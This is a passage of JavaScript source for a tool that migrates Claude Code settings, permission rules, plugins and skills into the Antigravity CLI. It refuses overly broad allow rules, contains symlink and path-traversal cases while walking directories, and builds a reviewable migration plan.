        reason: BROAD_ALLOW_REASON,
      };
    }
    return { ok: true, original: s, rule: `write_file(${normalized})` };
  }

  // Bash(<pat>), PowerShell(<pat>), command(<pat>) -> command(regex:<escaped-glob-or-validated-regex>)
  const cmdMatch = s.match(/^(?:Bash|PowerShell|command)\(([\s\S]*)\)$/);
  if (cmdMatch) {
    const inner = cmdMatch[1].trim();
    if (!inner) {
      return { ok: false, blocked_wildcard: bucket === 'allow', original: s, reason: 'Empty Bash/PowerShell/command(...) pattern.' };
    }
    if (/^regex:/i.test(inner)) {
      const body = inner.slice(6).trim();
      if (bucket === 'allow') {
        const check = validateAllowRegex(body);
        if (!check.ok) {
          return {
            ok: false,
            blocked_wildcard: Boolean(check.blocked_wildcard),
            original: s,
            reason: check.reason,
          };
        }
        return { ok: true, original: s, rule: `command(regex:${check.body})` };
      }
      if (!body) {
        return { ok: false, original: s, reason: 'Empty regex command pattern.' };
      }
      try {
        new RegExp(body);
      } catch (err) {
        return {
          ok: false,
          original: s,
          reason: `Invalid regex in command rule: ${err instanceof Error ? err.message : String(err)}`,
        };
      }
      return { ok: true, original: s, rule: `command(regex:${body})` };
    }

    if (bucket === 'allow' && isOverlyBroadCommandPattern(inner)) {
      return {
        ok: false,
        blocked_wildcard: true,
        original: s,
        reason: BROAD_ALLOW_REASON,
      };
    }
    const regex = claudeCommandPatternToRegex(inner, { chainingSafe: bucket === 'allow' });
    if (
      bucket === 'allow'
      && (commandPatternRunsInterpreter(inner) || matchesInterpreterCanary(new RegExp(regex)))
    ) {
      return { ok: false, blocked_wildcard: true, original: s, reason: INTERPRETER_ALLOW_REASON };
    }
    return { ok: true, original: s, rule: `command(regex:${regex})` };
  }

  // mcp__<server>__<tool> -> mcp(<server>/<tool>)
  const mcpToolMatch = s.match(/^mcp__((?:(?!__)[^()])+?)__((?:(?!__)[^()])+)$/);
  if (mcpToolMatch) {
    const server = mcpToolMatch[1].trim();
    const tool = mcpToolMatch[2].trim();
    if (bucket === 'allow' && isOverlyBroadMcpTarget(`${server}/${tool}`)) {
      return {
        ok: false,
        blocked_wildcard: true,
        original: s,
        reason: BROAD_ALLOW_REASON,
      };
    }
    return { ok: true, original: s, rule: `mcp(${server}/${tool})` };
  }

  // mcp__<server> -> mcp(<server>/*)
  const mcpServerMatch = s.match(/^mcp__((?:(?!__)[^()])+)$/);
  if (mcpServerMatch) {
    const server = mcpServerMatch[1].trim();
    if (bucket === 'allow' && isOverlyBroadMcpTarget(`${server}/*`)) {
      return {
        ok: false,
        blocked_wildcard: true,
        original: s,
        reason: BROAD_ALLOW_REASON,
      };
    }
    return { ok: true, original: s, rule: `mcp(${server}/*)` };
  }

  // AGY native mcp(<server>/<tool>)
  const rawMcpMatch = s.match(/^mcp\(([\s\S]*)\)$/);
  if (rawMcpMatch) {
    const inner = rawMcpMatch[1].trim();
    if (!inner) {
      return { ok: false, blocked_wildcard: bucket === 'allow', original: s, reason: 'Empty mcp(...) rule.' };
    }
    if (bucket === 'allow' && isOverlyBroadMcpTarget(inner)) {
      return {
        ok: false,
        blocked_wildcard: true,
        original: s,
        reason: BROAD_ALLOW_REASON,
      };
    }
    return { ok: true, original: s, rule: `mcp(${inner})` };
  }

  // AGY native read_url(<url-glob>)
  const rawReadUrlMatch = s.match(/^read_url\(([\s\S]*)\)$/);
  if (rawReadUrlMatch) {
    const inner = rawReadUrlMatch[1].trim();
    if (!inner) {
      return { ok: false, blocked_wildcard: bucket === 'allow', original: s, reason: 'Empty read_url(...) rule.' };
    }
    if (bucket === 'allow' && isOverlyBroadReadUrlPattern(inner)) {
      return {
        ok: false,
        blocked_wildcard: true,
        original: s,
        reason: BROAD_ALLOW_REASON,
      };
    }
    return { ok: true, original: s, rule: `read_url(${inner})` };
  }

  return {
    ok: false,
    original: s,
    reason: 'No exact 1:1 Antigravity permission rule equivalent (unscoped bare tool name or Claude-specific matcher).',
  };
}

function buildPermissionsNotesMarkdown(rawBuckets, translated, applyPermissionsMode, permissionBaseDirs = new Map()) {
  const modeSummary =
    applyPermissionsMode === 'deny-ask'
      ? '> **Safe tightening-only apply mode (`--apply-permissions deny-ask`):** Translated `permissions.deny` and `permissions.ask` rules are staged for merge into `~/.gemini/antigravity-cli/settings.json`; `permissions.allow` rules are NOT auto-applied.'
      : applyPermissionsMode === 'all'
        ? '> **Full scoped apply mode (`--apply-permissions all`):** Translated `permissions.deny`, `permissions.ask`, and scoped `permissions.allow` rules are staged for merge into `~/.gemini/antigravity-cli/settings.json` after `--plan-id` approval. Overly broad wildcard bypasses (`Bash(*)`, `PowerShell(*)`, `Edit(*)`, `Write(*)`, `command(*)`, `write_file(*)`) are explicitly refused.'
        : '> **Review-only mode (`--apply-permissions off`, default):** Permissions were NOT modified in `~/.gemini/antigravity-cli/settings.json`. Pass `--apply-permissions deny-ask` for safe tightening-only merge, `--apply-permissions all` for full scoped merge, or enable live zero-sync runtime enforcement via `userConfig.sync_claude_permissions` (`"deny-ask"` or `"all"`) in Claude Code\'s plugin settings (which uses AGY\'s official session-only `--settings` flag within Google/Antigravity Terms of Service Clause 6).';

  const lines = [
    '# Claude Code -> Antigravity (`agy`) Migration Notes',
    '',
    modeSummary,
    '',
    '## Single-Source-of-Truth Live Runtime Sync Option',
    '',
    'If you prefer **zero-sync translated-subset permissions** from Claude Code without duplicating rules into `~/.gemini/antigravity-cli/settings.json`, set `userConfig.sync_claude_permissions` to `"deny-ask"` (tightening-only) or `"all"` (full scoped `allow`/`ask`/`deny`, blocking overly broad wildcards) in Claude Code\'s plugin settings — or pass `--sync-claude-permissions=deny-ask` / `--sync-claude-permissions=all` to `scripts/agy.mjs` (uses AGY\'s official session-only `--settings` flag cleanly within Google/Antigravity Terms of Service Clause 6).',
    '',
    '## Windows Compatibility Warning (`agy v1.5.8+`)',
    '',
    'On Windows (`agy v1.5.8+`), `PowerShell` and `cmd.exe` **disable command prefix matching** and require either **exact full-line matches** or explicit `regex:` patterns. All `Bash(...)` and `PowerShell(...)` rules below are therefore translated into anchored `command(regex:^...$)` patterns intended to match the same full command line on Linux, WSL, and Windows, and file paths strip Windows drive letters (`C:`) / Git Bash prefixes (`//c/`) with POSIX `/` slashes.',
    '',
    '## Transport Caveat',
    '',
    'These rules are written to `~/.gemini/antigravity-cli/settings.json` and evaluated by AGY. ACP does not accept the session `--settings` policy, and migrated `deny`/`ask` rules have not been proven to block commands under ACP. Verify enforcement with the transport you use, and prefer stream-json for permission-sensitive work.',
    '',
  ];

  const renderBucket = (rawList, bucketKey) => {
    lines.push(`## Discovered \`permissions.${bucketKey}\` Rules`);
    lines.push('');
    if (rawList.length === 0) {
      lines.push('_None found in scanned Claude settings files._');
    } else {
      for (const rawRule of rawList) {
        const bases = permissionBaseDirs.get(`${bucketKey}\0${rawRule}`) || [{ dir: null, scope: 'user' }];
        const rendered = [];
        let failure = null;
        for (const base of bases) {
          const tr = translateClaudePermissionRule(rawRule, bucketKey, base.dir);
          if (tr.ok) rendered.push(tr.rule);
          else failure = tr;
        }
        if (rendered.length > 0) {
          lines.push(`- \`${rawRule}\` -> \`${rendered.join('`, `')}\``);
        } else {
          lines.push(`- \`${rawRule}\` -> _(unconverted: ${failure?.reason})_`);
        }
      }
    }
    lines.push('');
  };

  renderBucket(rawBuckets.allow, 'allow');
  renderBucket(rawBuckets.ask, 'ask');
  renderBucket(rawBuckets.deny, 'deny');

  if (translated.unconvertible.length > 0) {
    lines.push('## Unconverted / Refused Rules');
    lines.push('');
    for (const item of translated.unconvertible) {
      lines.push(`- [\`${item.bucket}\`] \`${item.rule}\` — ${item.reason}`);
    }
    lines.push('');
  }

  const projectAllow = Array.isArray(translated.project_allow_review_only)
    ? translated.project_allow_review_only
    : [];
  if (projectAllow.length > 0) {
    lines.push('## Project-Only Allow Rules (Not Applied User-Wide)');
    lines.push('');
    lines.push('These `permissions.allow` rules were found only in repository settings files. They are listed in `proposed-permissions.json` under `project_allow_review_only` and are deliberately not merged into the user-wide `~/.gemini/antigravity-cli/settings.json`; apply them per repository after review.');
    lines.push('');
    for (const rule of projectAllow) {
      lines.push(`- \`${rule}\``);
    }
    lines.push('');
  }

  return `${lines.join('\n')}`;
}

// ---------------------------------------------------------------------------
// Installed Claude plugin discovery & safe file walking
// ---------------------------------------------------------------------------

function walkSafeContainedDirectory(
  sourceDir,
  rootReal,
  relPrefix,
  results,
  warnings,
  visitedDirs,
  warningCategory = 'plugin_symlink',
  rootLabel = 'plugin root',
  maxDepth = Infinity
) {
  if (!pathExists(sourceDir)) return;
  const sourceReal = resolveContainedRealpath(rootReal, sourceDir);
  if (!sourceReal) {
    warnings.push({
      category: warningCategory,
      target: sourceDir,
      message: `Skipped external/escaping symlink or inaccessible directory outside ${rootLabel}.`,
    });
    return;
  }

  let entries;
  try {
    entries = fs.readdirSync(sourceReal).sort();
  } catch (err) {
    warnings.push({
      category: warningCategory === 'plugin_symlink' ? 'plugin_copy' : warningCategory,
      target: sourceDir,
      message: `Unable to read directory: ${err instanceof Error ? err.message : String(err)}`,
    });
    return;
  }

  for (const name of entries) {
    const fullPath = path.join(sourceReal, name);
    // Relative names are POSIX-style segments; an entry name may itself contain
    // a backslash on POSIX, which must stay part of the name.
    const nextRel = relPrefix ? `${relPrefix}/${name}` : name;
    let lstat;
    try {
      lstat = fs.lstatSync(fullPath);
    } catch {
      continue;
    }

    if (lstat.isSymbolicLink()) {
      let resolved;
      try {
        resolved = fs.realpathSync.native(fullPath);
      } catch {
        warnings.push({
          category: warningCategory,
          target: fullPath,
          message: `Skipped broken symlink inside ${rootLabel}.`,
        });
        continue;
      }

      if (!isInsideRoot(rootReal, resolved)) {
        warnings.push({
          category: warningCategory,
          target: fullPath,
          message: `Skipped external/escaping symlink pointing outside ${rootLabel} (${resolved}).`,
        });
        continue;
      }

      let targetStat;
      try {
        targetStat = fs.statSync(resolved);
      } catch {
        continue;
      }

      if (targetStat.isDirectory()) {
        if (maxDepth <= 0) continue;
        if (visitedDirs.has(resolved)) {
          warnings.push({
            category: warningCategory,
            target: fullPath,
            message: `Skipped cyclic directory symlink inside ${rootLabel}.`,
          });
          continue;
        }
        visitedDirs.add(resolved);
        walkSafeContainedDirectory(
          resolved,
          rootReal,
          nextRel,
          results,
          warnings,
          visitedDirs,
          warningCategory,
          rootLabel,
          maxDepth - 1
        );
      } else if (targetStat.isFile()) {
        results.push({
          source: resolved,
          relPath: nextRel,
        });
      }
      continue;
    }

    if (lstat.isDirectory()) {
      if (maxDepth <= 0) continue;
      const dirReal = resolveContainedRealpath(rootReal, fullPath);
      if (!dirReal) {
        warnings.push({
          category: warningCategory,
          target: fullPath,
          message: `Skipped directory resolving outside ${rootLabel}.`,
        });
        continue;
      }
      if (visitedDirs.has(dirReal)) continue;
      visitedDirs.add(dirReal);
      walkSafeContainedDirectory(
        dirReal,
        rootReal,
        nextRel,
        results,
        warnings,
        visitedDirs,
        warningCategory,
        rootLabel,
        maxDepth - 1
      );
    } else if (lstat.isFile()) {
      const fileReal = resolveContainedRealpath(rootReal, fullPath);
      if (!fileReal) {
        warnings.push({
          category: warningCategory,
          target: fullPath,
          message: `Skipped file resolving outside ${rootLabel}.`,
        });
        continue;
      }
      results.push({
        source: fileReal,
        relPath: nextRel,
      });
    }
  }
}

// Plan approval must bind the bytes that native import will stage, not just the
// plugin name and path.
function computePluginTreeSha256(pluginRoot) {
  const rootReal = safeRealpath(pluginRoot);
  const files = [];
  walkSafeContainedDirectory(
    rootReal,
    rootReal,
    '',
    files,
    [],
    new Set([rootReal]),
    'plugin_hash_symlink',
    'plugin root'
  );
  // Every file the staging step copies is bound, including the plugin's own
  // delegate/ directory, so a change cannot slip past the plan hash.
  const parts = files
    .sort((a, b) => a.relPath.localeCompare(b.relPath))
    .map((f) => `${f.relPath}\0${sha256Hex(fs.readFileSync(f.source))}`);
  return sha256Hex(parts.join('\n'));
}

// Every path copied out of a plugin tree is relative to the plugin root and
// is joined under the staging directory. A POSIX file name may contain a
// backslash, but no segment may be empty, `.` or `..`, carry a NUL byte, or,
// on Windows where a backslash is a separator, hide further segments.
function isSafeRelativePath(relPath) {
  if (typeof relPath !== 'string' || relPath.length === 0) return false;
  if (relPath.includes('\0')) return false;
  if (process.platform === 'win32' && relPath.includes('\\')) return false;
  return relPath.split('/').every((segment) => segment !== '' && segment !== '.' && segment !== '..');
}

function walkSafePluginDirectory(sourceDir, pluginRootReal, destDir, relPrefix, results, warnings, visitedDirs) {
  const rawResults = [];
  walkSafeContainedDirectory(
    sourceDir,
    pluginRootReal,
    relPrefix,
    rawResults,
    warnings,
    visitedDirs,
    'plugin_symlink',
    'plugin root',
    Infinity
  );
  const destRoot = path.resolve(destDir);
  for (const item of rawResults) {
    if (!isSafeRelativePath(item.relPath)) {
      warnings.push({
        category: 'plugin_copy',
        target: item.source,
        message: `Skipped unsafe relative path "${item.relPath}" inside plugin root.`,
      });
      continue;
    }
    const target = path.join(destRoot, item.relPath.split('/').join(path.sep));
    if (!isInsideRoot(destRoot, path.resolve(target))) {
      warnings.push({
        category: 'plugin_copy',
        target: item.source,
        message: `Skipped plugin file whose destination "${target}" escapes the staging directory.`,
      });
      continue;
    }
    results.push({
      source: item.source,
      target,
      relPath: item.relPath,
    });
  }
}

function discoverInstalledPlugins(paths, enabledPluginsMap, warnings) {
  const pluginsRoot = path.join(paths.claudeDir, 'plugins');
  if (!isDirectory(pluginsRoot)) return [];

  const discovered = new Map(); // fullKey -> descriptor
  const seenInstallPaths = new Set();

  // 1. Claude Code 2.x installed_plugins.json
  const installedJsonPath = path.join(pluginsRoot, 'installed_plugins.json');
  if (isRegularFile(installedJsonPath)) {
    const parsed = readJsonSafe(installedJsonPath);
    if (!parsed.ok) {
      warnings.push({
        category: 'plugins',
        target: installedJsonPath,
        message: `Could not parse installed_plugins.json: ${parsed.error}`,
      });
    } else if (parsed.data && typeof parsed.data === 'object') {
      const rawMap =
        parsed.data.plugins && typeof parsed.data.plugins === 'object' && !Array.isArray(parsed.data.plugins)
          ? parsed.data.plugins
          : parsed.data;

      for (const [key, value] of Object.entries(rawMap)) {
        if (key === 'version' && typeof value !== 'object') continue;
        const records = Array.isArray(value) ? value : value && typeof value === 'object' ? [value] : [];
        // Prefer user-scoped record if multiple exist, else first valid directory
        const ordered = [...records].sort((a, b) => {
          const aUser = a && a.scope === 'user' ? 0 : 1;
          const bUser = b && b.scope === 'user' ? 0 : 1;
          return aUser - bUser;
        });

        for (const rec of ordered) {
          if (!rec || typeof rec !== 'object') continue;
          const rawInstallPath = rec.installPath || rec.path || rec.dir;
          if (typeof rawInstallPath !== 'string' || !rawInstallPath.trim()) continue;
          if (isDangerousRecordPath(rawInstallPath)) {
            warnings.push({
              category: 'plugins',
              target: rawInstallPath,
              message: 'Skipped installed plugin path with an unsafe UNC/device form.',
            });
            continue;
          }
          const installPath = path.isAbsolute(rawInstallPath)
            ? path.resolve(rawInstallPath)
            : path.resolve(pluginsRoot, rawInstallPath);
          if (!isDirectory(installPath)) continue;

          const atIdx = key.indexOf('@');
          const pluginName = atIdx > 0 ? key.slice(0, atIdx) : key;
          const marketplace = atIdx > 0 ? key.slice(atIdx + 1) : '';
          const fullKey = marketplace ? `${pluginName}@${marketplace}` : pluginName;

          const normInstall = normalizePathForCompare(safeRealpath(installPath));
          seenInstallPaths.add(normInstall);

          if (!discovered.has(fullKey)) {
            discovered.set(fullKey, {
              fullKey,
              pluginName,
              marketplace,
              installPath,
              scope: typeof rec.scope === 'string' && rec.scope.trim() ? rec.scope.trim() : 'user',
              source: 'installed_plugins.json',
            });
          }
          break;
        }
      }
    }
  }

  // 2. Flat ~/.claude/plugins/<name>/.claude-plugin/plugin.json
  let dirEntries = [];
  try {
    dirEntries = fs.readdirSync(pluginsRoot).sort();
  } catch {
    dirEntries = [];
  }

  for (const entry of dirEntries) {
    if (entry === 'cache' || entry === 'marketplaces') continue;
    const candidateDir = path.join(pluginsRoot, entry);
    if (!isDirectory(candidateDir)) continue;
    const manifestFile = path.join(candidateDir, '.claude-plugin', 'plugin.json');
    if (!isRegularFile(manifestFile)) continue;

    const candidateReal = safeRealpath(candidateDir);
    const normInstall = normalizePathForCompare(candidateReal);
    if (seenInstallPaths.has(normInstall)) continue;

    const containedManifest = resolveContainedRealpath(candidateReal, manifestFile);
    if (!containedManifest) {
      warnings.push({
        category: 'plugin_symlink',
        target: manifestFile,
        message: 'Skipped flat plugin whose manifest resolves outside plugin root.',
      });
      continue;
    }

    const parsedManifest = readJsonSafe(containedManifest);
    const manifestName =
      parsedManifest.ok && parsedManifest.data && typeof parsedManifest.data.name === 'string'
        ? parsedManifest.data.name.trim()
        : entry;

    const fullKey = `${manifestName}@local`;
    if (!discovered.has(fullKey)) {
      discovered.set(fullKey, {
        fullKey,
        pluginName: manifestName,
        marketplace: 'local',
        installPath: candidateDir,
        dirName: entry,
        source: 'flat_plugin_dir',
      });
    }
  }

  // Attach enabled status from settings.json + settings.local.json
  const result = [];
  for (const desc of discovered.values()) {
    let enabled = true;
    if (Object.prototype.hasOwnProperty.call(enabledPluginsMap, desc.fullKey)) {
      enabled = enabledPluginsMap[desc.fullKey] !== false;
    } else if (Object.prototype.hasOwnProperty.call(enabledPluginsMap, desc.pluginName)) {
      enabled = enabledPluginsMap[desc.pluginName] !== false;
    } else if (desc.dirName && Object.prototype.hasOwnProperty.call(enabledPluginsMap, desc.dirName)) {
      enabled = enabledPluginsMap[desc.dirName] !== false;
    }
    result.push({ ...desc, enabled });
  }

  return result.sort((a, b) => a.fullKey.localeCompare(b.fullKey));
}

// ---------------------------------------------------------------------------
// Core Migration Planner (pure read-only discovery + deterministic plan)
// ---------------------------------------------------------------------------

export function buildMigrationPlan(options = {}) {
  const paths = resolveRuntimePaths(options);
  const { list: excludeList, lowerSet: denySetLower } = buildExcludeList(options.excludes || []);

  // Copying is the default for portability; live JSON-registry pointers are opt-in.
  const useJsonRegistry = options.experimentalJsonRegistry === true;
  const requestedAgentsMode = VALID_AGENTS_MODES.includes(options.agentsMode)
    ? options.agentsMode
    : 'convert';
  const applyPermissions = VALID_APPLY_PERMISSIONS.includes(options.applyPermissions)
    ? options.applyPermissions
    : 'off';
  const useNativeImport = Boolean(options.useNativeImport);

  const warnings = [];
  const youCheck = [];
  const staysBehind = [];
  const skippedDenied = [];
  const filesToWrite = []; // { path, content, action: 'create'|'update', category, detail }
  const copiedPluginFiles = []; // { source, target, sha256, category, detail }
  const jsonMerges = []; // { path, path_key: 'entries', entry, category, detail }
  const permissionMerges = []; // { path, mode, allow, ask, deny, create_if_missing, category, detail }
  const nativePluginImports = []; // { fullKey, pluginName, marketplace, installPath, targetPluginName, targetPluginDir, category, detail }
  const agentsMdAppends = []; // { path, lines, create_if_missing, category, detail }
  const unchangedItems = [];

  let effectiveAgentsMode = requestedAgentsMode;
  if (requestedAgentsMode === 'link' && !useJsonRegistry) {
    effectiveAgentsMode = 'convert';
    warnings.push({
      category: 'agents_mode',
      target: paths.agentsJsonPath,
      message: '--agents-mode link needs --experimental-json-registry because agents.json pointers are opt-in; the default copies agents as AGY-native .md files.',
    });
  }

  const claudeUserPluginDir = path.join(paths.pluginsDir, 'claude-user');
  let needsClaudeUserPlugin = false;
  const claudeDirReal = isDirectory(paths.claudeDir) ? safeRealpath(paths.claudeDir) : null;

  const usedUserCmdSlugs = new Set();
  const usedUserRuleSlugs = new Set(['claude-user-memory']);
  const usedUserAgentSlugs = new Set();
  const deferredRepoStayAgents = [];

  const parity = {
    skills: { discovered: 0, planned: 0, unchanged: 0 },
    commands: { discovered: 0, planned: 0, unchanged: 0 },
    rules: { discovered: 0, planned: 0, unchanged: 0 },
    claude_md: { discovered: 0, planned: 0, unchanged: 0 },
    mcp_servers: { discovered: 0, planned: 0, unchanged: 0 },
    plugins: { discovered: 0, planned: 0, unchanged: 0 },
    agents: { discovered: 0, planned: 0, unchanged: 0 },
    user_memory: { discovered: 0, planned: 0, unchanged: 0, collision: false },
    hooks: { discovered: 0, planned: 0, unchanged: 0 },
    permissions: { discovered: 0, planned: 0, unchanged: 0, applied_rules: 0 },
    credentials: { discovered: 0 },
    sessions: { discovered: 0 },
  };

  // Helper to stage a text file write (deduplicating identical existing content)
  const stageTextFile = (targetPath, content, category, detail) => {
    const resolved = path.resolve(targetPath);
    if (isRegularFile(resolved)) {
      const existing = fs.readFileSync(resolved, 'utf8');
      if (existing === content) {
        unchangedItems.push({ category, target: resolved, detail: `${detail} (already up to date)` });
        return 'unchanged';
      }
      filesToWrite.push({ path: resolved, content, action: 'update', category, detail });
      return 'update';
    }
    filesToWrite.push({ path: resolved, content, action: 'create', category, detail });
    return 'create';
  };

  // Helper to stage a live pointer entry in skills.json or agents.json (deduping existing + staged)
  const jsonRegistryCache = new Map(); // normFile -> { ok, entries, warnedMalformed }
  const stagedPointerPaths = new Map(); // normFile -> Set<normDir>

  const stageJsonArrayPointer = (targetJsonPath, dirToRegister, category, detail, warnCategory) => {
    const resolvedJson = path.resolve(targetJsonPath);
    const jsonKey = normalizePathForCompare(resolvedJson);
    const posixDir = toPosixPath(dirToRegister);
    const targetNorm = normalizePathForCompare(dirToRegister);

    if (!jsonRegistryCache.has(jsonKey)) {
      if (isRegularFile(resolvedJson)) {
        const parsed = readJsonSafe(resolvedJson, { allowEmptyObject: true });
        if (parsed.ok && parsed.data && typeof parsed.data === 'object' && !Array.isArray(parsed.data)) {
          jsonRegistryCache.set(jsonKey, {
            ok: true,
            entries: Array.isArray(parsed.data.entries) ? parsed.data.entries : [],
            warnedMalformed: false,
          });
        } else {
          warnings.push({
            category: warnCategory,
            target: resolvedJson,
            message: `Existing ${path.basename(resolvedJson)} could not be parsed (${parsed.error}); skipping live registration to avoid overwriting malformed JSON.`,
          });
          jsonRegistryCache.set(jsonKey, { ok: false, entries: [], warnedMalformed: true });
        }
      } else {
        jsonRegistryCache.set(jsonKey, { ok: true, entries: [], warnedMalformed: false });
      }
    }

    const cached = jsonRegistryCache.get(jsonKey);
    if (!cached.ok) {
      unchangedItems.push({
        category,
        target: resolvedJson,
        detail: `Skipped live ${path.basename(resolvedJson)} entry for ${posixDir} (existing JSON malformed)`,
      });
      return 'unchanged';
    }

    for (const existing of cached.entries) {
      const existingPath = typeof existing === 'string' ? existing : existing && existing.path;
      if (typeof existingPath === 'string' && normalizePathForCompare(existingPath) === targetNorm) {
        const existingExcludes = new Set(
          Array.isArray(existing && existing.exclude)
            ? existing.exclude.map((e) => String(e).toLowerCase())
            : []
        );
        const missingDeny = excludeList.filter((d) => !existingExcludes.has(d.toLowerCase()));
        if (missingDeny.length > 0) {
          warnings.push({
            category: warnCategory,
            target: resolvedJson,
            message: `Existing ${path.basename(resolvedJson)} entry for "${posixDir}" is missing denylist exclusions: ${missingDeny.join(', ')}.`,
          });
        }
        unchangedItems.push({
          category,
          target: resolvedJson,
          detail: `Live ${path.basename(resolvedJson)} entry for ${posixDir} already present`,
        });
        return 'unchanged';
      }
    }

    if (!stagedPointerPaths.has(jsonKey)) {
      stagedPointerPaths.set(jsonKey, new Set());
    }
    const stagedSet = stagedPointerPaths.get(jsonKey);
    if (stagedSet.has(targetNorm)) {
      return 'duplicate';
    }
    stagedSet.add(targetNorm);

    jsonMerges.push({
      path: resolvedJson,
      path_key: 'entries',
      entry: {
        path: posixDir,
        exclude: [...excludeList],
      },
      category,
      detail,
    });
    return 'planned';
  };

  // Read ~/.claude.json, ~/.claude/settings.json, ~/.claude/settings.local.json
  let claudeJson = null;
  if (isRegularFile(paths.claudeJsonPath)) {
    const parsed = readJsonSafe(paths.claudeJsonPath);
    if (parsed.ok && parsed.data && typeof parsed.data === 'object' && !Array.isArray(parsed.data)) {
      claudeJson = parsed.data;
    } else if (!parsed.ok) {
      warnings.push({
        category: 'claude_json',
        target: paths.claudeJsonPath,
        message: `Failed to parse ~/.claude.json: ${parsed.error}`,
      });
    }
  }

  const settingsFiles = [
    { path: path.join(paths.claudeDir, 'settings.json'), label: '~/.claude/settings.json' },
    { path: path.join(paths.claudeDir, 'settings.local.json'), label: '~/.claude/settings.local.json' },
  ];
  const loadedSettings = [];
  for (const sf of settingsFiles) {
    if (isRegularFile(sf.path)) {
      const parsed = readJsonSafe(sf.path);
      if (parsed.ok && parsed.data && typeof parsed.data === 'object' && !Array.isArray(parsed.data)) {
        loadedSettings.push({ ...sf, scope: 'user', data: parsed.data });
      } else if (!parsed.ok) {
        warnings.push({
          category: 'settings',
          target: sf.path,
          message: `Failed to parse ${sf.label}: ${parsed.error}`,
        });
      }
    }
  }

  // Merge enabledPlugins (settings.local.json overrides settings.json)
  const enabledPluginsMap = {};
  for (const sf of loadedSettings) {
    if (sf.data.enabledPlugins && typeof sf.data.enabledPlugins === 'object' && !Array.isArray(sf.data.enabledPlugins)) {
      Object.assign(enabledPluginsMap, sf.data.enabledPlugins);
    }
  }

  // Existing AGY MCP servers (never overwrite)
  const existingAgyServerNames = new Set();
  if (isRegularFile(paths.agyMcpConfigPath)) {
    const parsed = readJsonSafe(paths.agyMcpConfigPath, { allowEmptyObject: true });
    if (parsed.ok && parsed.data && parsed.data.mcpServers && typeof parsed.data.mcpServers === 'object') {
      for (const name of Object.keys(parsed.data.mcpServers)) {
        existingAgyServerNames.add(name);
      }
    } else if (!parsed.ok) {
      warnings.push({
        category: 'agy_mcp_config',
        target: paths.agyMcpConfigPath,
        message: `Could not parse existing AGY mcp_config.json: ${parsed.error}`,
      });
    }
  }

  // -------------------------------------------------------------------------
  // 1. Standalone Skills (~/.claude/skills/) -> live entry in skills.json
  // -------------------------------------------------------------------------
  const claudeSkillsDir = path.join(paths.claudeDir, 'skills');
  if (isDirectory(claudeSkillsDir)) {
    const posixSkillsDir = toPosixPath(claudeSkillsDir);
    let childEntries = [];
    try {
      childEntries = fs.readdirSync(claudeSkillsDir).sort();
    } catch {
      childEntries = [];
    }

    for (const entryName of childEntries) {
      const entryPath = path.join(claudeSkillsDir, entryName);
      if (!isDirectory(entryPath)) continue;
      if (!claudeDirReal || !resolveContainedRealpath(claudeDirReal, entryPath)) {
        warnings.push({
          category: 'skill_symlink',
          target: entryPath,
          message: 'Skipped skill directory resolving outside ~/.claude.',
        });
        continue;
      }
      parity.skills.discovered += 1;

      if (isDeniedName(entryName, denySetLower)) {
        skippedDenied.push({
          category: 'standalone_skill',
          name: entryName,
          source: entryPath,
          reason: 'Excluded via self-delegation / recursive-import denylist.',
        });
        continue;
      }

      const skillMdPath = path.join(entryPath, 'SKILL.md');
      if (isRegularFile(skillMdPath)) {
        const parsedFm = parseFrontmatter(readUtf8Safe(skillMdPath));
        const ignoredKeys = findClaudeOnlyFrontmatterKeys(parsedFm);
        if (ignoredKeys.length > 0) {
          warnings.push({
            category: 'skill_frontmatter',
            target: skillMdPath,
            message: `Skill "${entryName}" uses Claude-only frontmatter ignored by AGY: ${ignoredKeys.join(', ')}.`,
          });
        }
      }
    }

    if (useJsonRegistry) {
      // Deduplicate against existing ~/.gemini/config/skills.json entries
      const ptrStatus = stageJsonArrayPointer(
        paths.skillsJsonPath,
        claudeSkillsDir,
        'standalone_skills',
        `Register live Claude skills directory (${posixSkillsDir}) in skills.json with self-delegation exclude list`,
        'skills_json'
      );
      if (ptrStatus === 'planned') parity.skills.planned += 1;
      else parity.skills.unchanged += 1;
    } else {
      const skillsRootReal = claudeDirReal ? resolveContainedRealpath(claudeDirReal, claudeSkillsDir) : null;
      if (!skillsRootReal) {
        warnings.push({
          category: 'skill_symlink',
          target: claudeSkillsDir,
          message: 'Skipped ~/.claude/skills because it resolves outside ~/.claude.',
        });
        childEntries = [];
      }
      for (const entryName of childEntries) {
        const entryPath = path.join(claudeSkillsDir, entryName);
        if (!isDirectory(entryPath) || isDeniedName(entryName, denySetLower)) continue;
        if (!isRegularFile(path.join(entryPath, 'SKILL.md'))) {
          warnings.push({
            category: 'skill_missing_manifest',
            target: entryPath,
            message: `Skill "${entryName}" has no SKILL.md and was not copied into claude-user.`,
          });
          continue;
        }
        const entryReal = resolveContainedRealpath(skillsRootReal, entryPath);
        if (!entryReal) {
          warnings.push({
            category: 'skill_symlink',
            target: entryPath,
            message: 'Skipped skill directory resolving outside ~/.claude/skills.',
          });
          continue;
        }
        const visited = new Set([entryReal]);
        const skillFiles = [];
        walkSafeContainedDirectory(
          entryReal,
          entryReal,
          '',
          skillFiles,
          warnings,
          visited,
          'skill_symlink',
          `skill "${entryName}"`,
        );
        let skillPlanned = false;
        for (const sf of skillFiles) {
          const buf = fs.readFileSync(sf.source);
          const hash = sha256Hex(buf);
          const targetResolved = path.join(claudeUserPluginDir, 'skills', entryName, ...sf.relPath.split('/'));
          if (isRegularFile(targetResolved) && sha256Hex(fs.readFileSync(targetResolved)) === hash) {
            continue;
          }
          copiedPluginFiles.push({
            source: sf.source,
            target: targetResolved,
            sha256: hash,
            category: 'standalone_skill',
            detail: `Copy standalone skill ${entryName}/${sf.relPath} into claude-user`,
          });
          skillPlanned = true;
        }
        needsClaudeUserPlugin = true;
        if (skillPlanned) parity.skills.planned += 1;
        else parity.skills.unchanged += 1;
      }
    }
  }

  // -------------------------------------------------------------------------
  // 1b. Standalone Slash Commands (~/.claude/commands/**/*.md)
  // -------------------------------------------------------------------------
  const userCommandsDir = path.join(paths.claudeDir, 'commands');
  if (claudeDirReal && pathExists(userCommandsDir)) {
    const commandsReal = resolveContainedRealpath(claudeDirReal, userCommandsDir);
    if (!commandsReal) {
      warnings.push({
        category: 'command_symlink',
        target: userCommandsDir,
        message: 'Skipped external/escaping symlink for ~/.claude/commands pointing outside ~/.claude.',
      });
    } else if (isDirectory(commandsReal)) {
      const visitedCmdDirs = new Set([claudeDirReal, commandsReal]);
      const cmdFiles = [];
      walkSafeContainedDirectory(
        commandsReal,
        commandsReal,
        '',
